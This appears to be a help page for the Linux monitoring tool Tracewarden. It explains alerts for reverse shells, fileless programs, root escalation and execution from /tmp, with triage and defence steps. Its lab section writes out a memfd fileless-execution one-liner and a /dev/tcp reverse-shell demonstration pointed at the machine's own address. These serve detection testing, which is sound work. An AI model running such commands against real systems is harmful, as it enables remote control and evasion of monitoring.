# Suspicious programs

For the alerts TW-EXE-002, TW-EXE-003, TW-EXE-004, TW-EXE-005 and TW-EXE-011.

## What happened

A program started, and something in the way it did is not ordinary. `actor.exe` is what started it, `target.exe` is the program.

| Alert | What happened | What to think |
| --- | --- | --- |
| TW-EXE-002 | It runs as root, and nothing gave it the right: no `sudo`, no `su` | Critical. There is hardly an honest reason |
| TW-EXE-004 | A shell answers to another machine (`target.remote_ip`) | Critical. Someone types commands here |
| TW-EXE-003 | A document or a server started a shell | High. A macro, or a flaw |
| TW-EXE-011 | The program has no file, it is only in memory | High. A few tools for containers do it |
| TW-EXE-005 | The program is in `/tmp`, `/var/tmp`, `/dev/shm` or `/run/user` | Medium. Installers, AppImage and `cargo test` do it too |

Honest reasons for the last one: you just opened an AppImage, installed something with a script, or compiled. Is the time right, and do you know
the program that started it?

If not, look before you stop it:

```sh
ps -o pid,ppid,user,lstart,cmd -p PID          # what it is, and since when (the PID is in the event)
sudo ls -l /proc/PID/exe /proc/PID/cwd         # the real file, even when it was removed
sudo ss -tnp | grep "pid=PID,"                 # whom it talks to
sudo cp /proc/PID/exe ~/evidence               # keep a copy: it works without a file too
```

**For TW-EXE-002 and TW-EXE-004, unplug the network first.** Then change your passwords from another device, and reinstall the machine: whoever
was root can have changed anything, `ps` included. `sudo tracewarden verify` says which programs of the system are not what they were.

## How the attack works

An attack is a chain of small programs. Each link is ordinary alone; the way they follow each other is not.

1. **Get in** ([T1203](https://attack.mitre.org/techniques/T1203/), [T1190](https://attack.mitre.org/techniques/T1190/)): a document or a request makes a program run
   a command. LibreOffice or nginx then starts a shell, which they never need.
2. **Get a hand on it** ([T1059.004](https://attack.mitre.org/techniques/T1059/004/)): a firewall stops who comes in, rarely what goes out. So the shell calls the attacker,
   and takes what comes back as its input: a *reverse shell*.
3. **Drop the tools** ([T1204.002](https://attack.mitre.org/techniques/T1204/002/), [T1620](https://attack.mitre.org/techniques/T1620/)): in `/tmp`, where anyone can write, or in memory only, to leave
   no file.
4. **Become root** ([T1068](https://attack.mitre.org/techniques/T1068/)): with a flaw of the kernel.

This is not only for servers of companies. *perfctl* has infected Linux machines for years: it copies itself into `/tmp`, runs from there, removes its
file, then tries a flaw to become root, and mines cryptocurrency when nobody is logged in. CVE-2024-1086, a flaw of the kernel fixed in January 2024,
was still used by ransomware in 2025.

## How to defend

- **Update, and restart after a new kernel**: `tracewarden audit` says when the newest is not the one that runs. Most flaws used are old.
- Do not paste `curl … | sh` from a page without reading what it does.
- Leave the macros of LibreOffice as they are: off for files that you did not write.
- For a tool of yours, click on **It is normal** under the alert, in the application, or run `sudo tracewarden approve 1234`, with its number: the alert comes back if its file changes. For a whole folder, in `/etc/tracewarden/config.toml`:

  ```toml
  [programs]
  allow = ["/home/alice/Applications", "/home/alice/.rustup"]
  ```

  It counts for what they start, and for starting them. Never put `/tmp`, `bash` or `python` there. Root and shells for another machine
  are told whatever is on this list.

**What Tracewarden does:** two small programs of ours in the kernel say each start, however short. What it is, where it really is, what started it,
and with which rights. The same start is told once every 10 minutes; root gained, programs without a file and shells for another
machine are told each time.

**What it does not see:**

- a shell behind a terminal of its own, which careful attackers add (`python3 -c 'import pty…'`), or one that goes through a pipe;
- a flaw in `sudo` or `pkexec` themselves: they have the right to become root;
- a script in `/tmp` given to `bash` or `python3`: the program is then `bash`;
- what a program does without starting another.

## Try it in a lab

On your own machine, with nothing dangerous. `tracewarden watch` in one terminal; in another:

1. `cp /usr/bin/true /tmp/tw-test && /tmp/tw-test`: TW-EXE-005.
2. Without a file, TW-EXE-011:

   ```sh
   python3 -c 'import os; f = os.memfd_create("tw-test"); os.write(f, open("/usr/bin/true", "rb").read()); os.execve(f, ["tw-test"], {})'
   ```

3. A shell for another machine, TW-EXE-004. Your own address stands for it, and `exit` is all it is told:

   ```sh
   ip=$(hostname -I | cut -d' ' -f1)
   (echo exit | nc -l "$ip" 4444 &) ; sleep 1; bash < "/dev/tcp/$ip/4444"
   ```

   `nc` that waits on a port is an alert of its own, TW-NET-017.
4. `rm /tmp/tw-test`.

There is nothing to try for TW-EXE-002: it takes a real flaw.

## Go further

- [perfctl, by Aqua Nautilus](https://www.aquasec.com/blog/perfctl-a-stealthy-malware-targeting-millions-of-linux-servers/)
- [CVE-2024-1086](https://nvd.nist.gov/vuln/detail/CVE-2024-1086)
- [GTFOBins](https://gtfobins.github.io/): how each ordinary tool can give a shell
- `docs/adr/0027-which-programs-start.md`: how starts are seen, and what is not
